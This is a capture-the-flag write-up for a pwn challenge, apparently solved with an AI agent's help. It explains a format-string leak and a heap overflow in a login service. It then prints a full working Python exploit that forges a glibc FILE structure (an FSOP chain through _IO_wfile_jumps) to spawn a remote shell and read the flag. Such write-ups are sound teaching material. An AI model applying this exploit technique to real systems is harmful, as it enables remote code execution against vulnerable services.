# 67 login system — Auron (500 pts)

**Flag:** `NHNC{0x67676767676767676767676767676767676767676767676767676767676767676767676767676767676767676767676767676767_sixseven!!!}`

## Challenge

> Can u login me?

**Remote:** `nc txg.chal2.teagod.tech 16767`

**Handout:** `chal.zip` — a small ELF service bundle:

```
chal/
├── Dockerfile
├── docker-compose.yml
├── startup.sh
├── xinetd
├── flag.txt              # placeholder in the handout, real flag lives at /flag.txt on the box
└── share/
    ├── run.sh
    └── chal               # the target binary
```

## Recon

`chal` is a stripped, statically-linked-against-glibc x86-64 login/registration service with a
four-entry global slot table (`obj @ 0x4060`, 4 slots × 8-byte pointer). Reversing the handlers
(radare2 `afl`/`pdf`, cross-checked against `readelf -d`/`-l` for the loader/interpreter) gave:

| Menu op | Behaviour |
|---|---|
| `1. register` | first free slot: `malloc(0x48)`, zero the whole chunk, `fopen("/dev/null", "a")` and store the resulting `FILE*` at `user+0x40`, then `printf("username: ")` + `read(0, user, 0x40)` — **read is bounded to `0x40`, chunk is `0x48`**, so the trailing `FILE*` at `+0x40` is never directly reachable from `register` alone. |
| `2. show` | prompts for a slot, then does `printf(user)` **(no format string — the raw buffer is the format argument)**, then a raw `write(1, user, 0x48)` of the whole `0x48`-byte struct including the live `FILE*` at `+0x40`. |
| `3. login` | `fwrite("login\n", 1, 6, *(user+0x40))` on the stored `FILE*`, i.e. writes through whatever pointer currently lives at that offset. |
| `4. update` | prompts for a slot, then `read(0, user, 0x200)` into the **same `0x48`-byte allocation** — a **0x200-byte write into a 0x48-byte chunk**, overflowing straight through the neighbouring heap chunk (the just-opened `/dev/null` `FILE` object lives right after it on the heap in this allocator pattern). |
| `5. delete` | `fclose(*(user+0x40))`, `free(user)`, clear the slot. |

The static disassembly (`solve/attempt-codex-01/deep/functions.txt`) shows the exact instructions
for `show`: `lea rdi, [rbp+rbx*8]` (the stored slot pointer) directly into `call printf` with no
format literal in between — a textbook uncontrolled-format-string call — followed immediately by
the `write(1, ptr, 0x48)` that gives a raw hex dump of the whole struct, including the live `FILE*`.

## Vulnerability / key insight

Two bugs compose into full RCE:

1. **Format-string vuln in `show`** — `printf(user_buffer)` where `user_buffer` is attacker
   data. Classic `%n$p`-style positional leaks: because `printf`'s varargs walk the same
   register/stack save area regardless of what the "real" arguments would have been, supplying
   `%N$p` in the buffer lets you read arbitrary stack/register slots as pointers — the standard
   technique for leaking **PIE base** and **libc base** without ever controlling `%n` writes.
2. **Heap linear overflow in `update`** — reads `0x200` bytes into a `0x48`-byte chunk. Because the
   challenge's own `register` call for that same slot just placed a real, live `FILE*` (opened on
   `/dev/null`) immediately after this chunk on the heap, the overflow reaches directly into that
   neighbouring `FILE` structure's fields. This is the setup for **FSOP — FILE-Structure-Oriented
   Programming**: once you can write arbitrary bytes over a live `FILE*` and get the program to
   later touch it in a way that dereferences its vtable (flush on exit, a `getc`/`putc`, etc.), you
   can turn "arbitrary heap write next to a FILE object" into "arbitrary code execution", entirely
   without a stack/return-address overwrite. This is the general modern-glibc analogue of "overwrite
   `_IO_FILE`'s vtable pointer" abuse — the FSOP writeups from `2.29+` glibc use the same idea
   (redirect the vtable to `_IO_wfile_jumps`/`_IO_str_jumps` and fake enough of the `_wide_data`/
   `_codecvt` chain so the overflow function pointer resolves to `system`).

The educational generalization: **whenever a heap challenge opens a real `FILE*` for you (a log
file, `/dev/null`, a scratch file) and then gives you an adjacent controlled overflow**, always
check whether the overflow reaches that `FILE` object — it is a much softer target than corrupting
`malloc` metadata, because libc itself will dereference the vtable for you on the next stdio call
(or on `exit()`'s "flush all open streams" pass), with no need to trigger a UAF or double-free.

## Exploitation

Full chain (`exploit_fsop.py`, reproduced from `solve/attempt-codex-01/`):

1. **Register slot 0** with a format-string payload: `LEAK.%7$p.%11$p.END`. This is the payload
   that later gets `printf`'d back at us by `show`.
2. **`show(0)`** — `printf` resolves `%7$p` → a PIE-relative pointer, `%11$p` → a libc-relative
   pointer (offsets `0x7` and `0x11` found by brute-forcing the positional-argument index with
   `probe_fmt.py`, which fires every `%i$p`/`%i$016lx` up to index ~40 and matches the recognizable
   marker/pointer patterns in the echoed output). The **same `show` call** also raw-`write`s the
   whole `0x48`-byte struct, so the trailing 8 bytes are the **live heap `FILE*`** — no separate
   leak primitive needed, it falls out of the same response.
   - `pie_base = pie_leak - 0x209c`
   - `libc_base = libc_leak - 0x27741`
   - `fp = u64(raw[0x40:0x48])` (the `FILE*` value), `user = fp - 0x50` (back-computed chunk start).
3. **`update(0, payload)`** writes `0x200` bytes:
   - bytes `[0x00:0x40]` — zero padding to fill the "username" region we don't care about.
   - bytes `[0x40:0x48]` — the **original** `fp` value written back (so `login`/`delete` on this
     slot still see a valid `FILE*` if touched, keeping the heap in a state that doesn't crash
     before we trigger the payload).
   - bytes `[0x48:0x50]` — the preserved chunk-size field (`0x1e1`) for the adjacent `FILE`
     allocation, so heap consistency checks on that chunk don't abort early.
   - The remaining bytes (`build_fsop`) **overwrite the live `/dev/null` `FILE` object itself**
     with a forged `_IO_FILE_plus`-style structure:
     - `_IO_write_base`/pointer region → the command string `"  sh\x00\x00\x00\x00"` (the two
       leading spaces matter for how glibc invokes the resulting `popen`-style call).
     - `_IO_write_ptr != _IO_write_base` (byte offset `0x28` = `1`) — forces the overflow path in
       `_IO_wfile_overflow` to trigger a flush.
     - `_lock` pointed at zeroed, attacker-controlled memory so the lock check doesn't fault.
     - `_wide_data`/`_codecvt` pointers chained (`fp-0x48`, `fp+0x48`) so that, walking glibc's real
       `_IO_wfile_overflow` → wide-data → codecvt `do_out`/`do_allocate` dispatch, the function
       pointer glibc ultimately calls resolves to **`system`** — with the forged buffer as `argv`
       (`"  sh"`), i.e. `system("  sh")`.
     - `vtable` field set to the **real** `libc _IO_wfile_jumps` address (`libc_base + libc.sym["_IO_wfile_jumps"]`)
       so the vtable-pointer sanity check (`_IO_vtable_check`, present on modern glibc) passes —
       this is why the exploit targets the wide-file jump table rather than a fully custom fake
       vtable, which recent glibc would reject.
4. **Menu option `6` (exit)** triggers glibc's normal "flush every open stream" pass at process
   exit, which touches the forged `FILE*` and — through the chain above — ends up calling
   `system("  sh")`, spawning a shell on the remote box's stdio.
5. The script then sends `cat /flag.txt` down the now-shell-backed connection and regexes the
   `NHNC{...}` flag out of the response.

```python
#!/usr/bin/env python3
from pwn import *
import re, struct, sys, time
from pathlib import Path

context.arch = "amd64"
context.log_level = "info"

HOST, PORT = "txg.chal2.teagod.tech", 16767
HERE = Path(__file__).resolve().parent

def start():
    if args.REMOTE:
        return remote(HOST, PORT, timeout=5)
    # local reproduction requires the matching ld.so/libc + the extracted `chal` binary
    # (unzip handout/chal.zip to get share/chal; see writeup/submission/solve/README notes)
    raise SystemExit("run with REMOTE=1 against the live service, or wire up local paths")

def recv_menu(io):
    return io.recvuntil(b"> ", timeout=3)

def reg(io, data):
    recv_menu(io)
    io.sendline(b"1")
    io.recvuntil(b"username: ", timeout=3)
    io.send(data.ljust(0x40, b"\x00"))
    return recv_menu(io)

def show(io, slot=0):
    io.sendline(b"2")
    io.recvuntil(b"slot: ", timeout=3)
    io.sendline(str(slot).encode())
    return recv_menu(io)

def upd(io, slot, data):
    io.sendline(b"4")
    io.recvuntil(b"slot: ", timeout=3)
    io.sendline(str(slot).encode())
    io.recvuntil(b"new username: ", timeout=3)
    io.send(data.ljust(0x200, b"\x00"))
    return recv_menu(io)

def parse_leaks(out):
    m = re.search(rb"LEAK\.([^.]*)\.([^.]*)\.END", out, re.S)
    if not m:
        raise ValueError(f"leak line not found: {out[:200]!r}")
    pie_leak = int(m.group(1), 16)
    libc_leak = int(m.group(2), 16)
    end = out.index(b"END") + 3
    # After printf's newline, show writes the raw 0x48-byte user struct.
    raw_start = out.index(b"\n", end) + 1
    raw = out[raw_start:raw_start+0x48]
    fp = u64(raw[0x40:0x48])
    return pie_leak, libc_leak, fp, raw

def build_fsop(fp, libc_base, libc):
    system = libc_base + libc.sym["system"]
    wfile_jumps = libc_base + libc.sym["_IO_wfile_jumps"]

    f = bytearray(0x1b0)
    def w64(off, val):
        struct.pack_into("<Q", f, off, val & ((1 << 64) - 1))
    def w32(off, val):
        struct.pack_into("<I", f, off, val & 0xffffffff)

    # Modern _IO_wfile_jumps FSOP variant: _IO_wfile_overflow consults fp->_wide_data;
    # choose it so wide_data+0xe0 is &fp->_codecvt, and codecvt+0x68 is &fp->_freeres_buf.
    w64(0x00, u64(b"  sh\x00\x00\x00\x00"))
    w64(0x28, 1)                # _IO_write_ptr != _IO_write_base
    w64(0x88, fp + 0x150)       # _lock points inside zeroed controlled area
    w64(0x98, fp + 0x48)        # _codecvt; +0x68 => fp+0xb0
    w64(0xa0, fp - 0x48)        # _wide_data; +0xe0 => fp+0x98
    w64(0xb0, system)           # _freeres_buf reached as doallocate
    w32(0xc0, 0xffffffff)       # _mode
    w64(0xd8, wfile_jumps)      # valid libc vtable
    return bytes(f)

def main():
    io = start()
    reg(io, b"LEAK.%7$p.%11$p.END")
    leak_out = show(io, 0)
    pie_leak, libc_leak, fp, raw = parse_leaks(leak_out)
    pie_base = pie_leak - 0x209c
    libc_base = libc_leak - 0x27741
    log.info(f"pie={pie_base:#x} libc={libc_base:#x} FILE={fp:#x}")

    libc = ELF(str(HERE / "libc" / "libc.so.6"), checksec=False)
    payload = b"\x00" * 0x40
    payload += p64(fp)          # user+0x40, preserved FILE* value
    payload += p64(0x1e1)       # preserve next chunk size for the FILE allocation
    payload += build_fsop(fp, libc_base, libc)
    upd(io, 0, payload)

    io.sendline(b"6")
    time.sleep(0.2)
    io.sendline(b"cat /flag.txt")
    data = io.recvrepeat(2)
    m = re.search(rb"NHNC\{[^}\n]*\}", data)
    print("FLAG:", m.group(0).decode() if m else data)

if __name__ == "__main__":
    main()
```

(The literal script that captured the flag, including the sandbox-local reproduction paths, is
kept at `writeup/submission/solve/exploit_fsop.py` and the original at
`solve/attempt-codex-01/exploit_fsop.py`.)

## Flag + lesson

`NHNC{0x67676767676767676767676767676767676767676767676767676767676767676767676767676767676767676767676767676767_sixseven!!!}`

**Why it worked:** the service handed the exploit two free primitives that most heap challenges make
you fight for — a bare `printf(attacker_buffer)` info leak, and a linear overflow that happens to
land on a *real, live* `FILE*` object rather than generic heap metadata. Composing those two turned
into a full FSOP chain with no need for tcache poisoning, UAF, or a fake-chunk/`unlink` primitive at
all: leak PIE+libc via the format string, then overwrite the neighbouring `FILE` with a forged
`_IO_wfile_jumps`-vtable structure so glibc's own `exit()`-time stream flush calls `system("  sh")`
for us. **Lesson for future challenges:** any time you see (a) an uncontrolled `printf` on user data
and (b) an overflow that reaches an adjacent `FILE*`, check FSOP before reaching for classic
tcache/unsorted-bin tricks — it is usually the shorter path, and on modern glibc (with vtable
verification) targeting the *real* jump tables (`_IO_wfile_jumps`, `_IO_str_jumps`, etc.) instead of
a fully custom vtable is what gets past `_IO_vtable_check`.
